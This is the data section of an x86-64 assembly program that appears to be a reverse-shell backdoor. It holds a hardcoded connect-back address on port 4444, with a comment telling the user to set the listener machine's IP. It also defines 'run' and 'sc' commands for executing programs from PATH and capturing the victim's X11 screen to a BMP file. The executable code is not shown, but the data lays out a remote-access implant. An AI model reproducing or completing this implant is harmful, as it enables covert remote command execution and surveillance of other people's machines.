.data
    exit_cmd_msg: .string "exit"
    unk_err: .string "unknown error\n"
    unk_len = .-unk_err
    screenshot: .string "sc"
    # "sc" screenshot works on X11 only (uses /tmp/.X11-unix/X0). It does not work on pure Wayland.
    x11_addr:
        .word 1
        .string "/tmp/.X11-unix/X0"
        .zero 108-19
    x11_handshake:
        .byte 'l'
        .byte 0
        .word 11
        .word 0
        .word 0
        .word 0
        .word 0
    x11_auth_err: .string "x11 auth required."
    x11_auth_len = .-x11_auth_err
    peer: .string "Peer closed."
    peer_len = .-peer
    sc: .string "sc"
    bmp_name: .string "image.bmp"
        bmp_header:
        .ascii "BM"
        .long 8294454
        .word 0,0
        .long 54
        .long 40
        .long 1920
        .long 1080
        .word 1
        .word 32
        .long 0
        .long 8294400
        .long 2835,2835
        .long 0,0
    getimage_err: .string "x11: GetImage failed with status: "
    getimage_err_len = .-getimage_err
    bmp_ok: .string "image.bmp has been generated.\n"
    bmp_ok_len = .-bmp_ok
    cmd_not_found_msg: .string "command not found\n"
    cmd_not_found_len = .-cmd_not_found_msg
    run: .string "run"
    pathes:
        .string "/bin/"
        .string "/usr/bin/"
        .string "/usr/local/bin/"
    command_not_found_path: .string "command isnt found in path, edit the pathes in \"include/shell.inc\"\n"
    command_not_found_len = .-command_not_found_path
    x11_file_not_found: .string "\"\/tmp/.X11-unix/X0\" isnt found, \"sc\" cant run.\n"
    x11_file_not_len = .-x11_file_not_found
    sock_err_msg: .string "sock err"
    sock_err_len =  .-sock_err_msg
    sockaddr_struc:
        .word 2 # ipv4
        .word 0x5c11 # port 4444
        .long 0x0307a8c0 # change this to the IP of the machine where you launch the listener
        .quad 0
    env_display: .string "DISPLAY=:0"
    env_path: .string "PATH=/bin:/usr/bin:/usr/local/bin"
.bss
    input_buf: .skip 128
    file_fd: .skip 8
    bytes_8_buf: .skip 8
    x11_buf: .skip 8192
    root_id: .skip 4
    getimg_req: .skip 20
    reply_hdr:  .skip 32
    buf_ptr: .skip 8
    bmp_buf: .skip 54
    bmp_total_len: .skip 8
    run_argv: .skip 16
    cmd_path: .skip 128
    listener: .skip 4
    run_envp: .skip 24
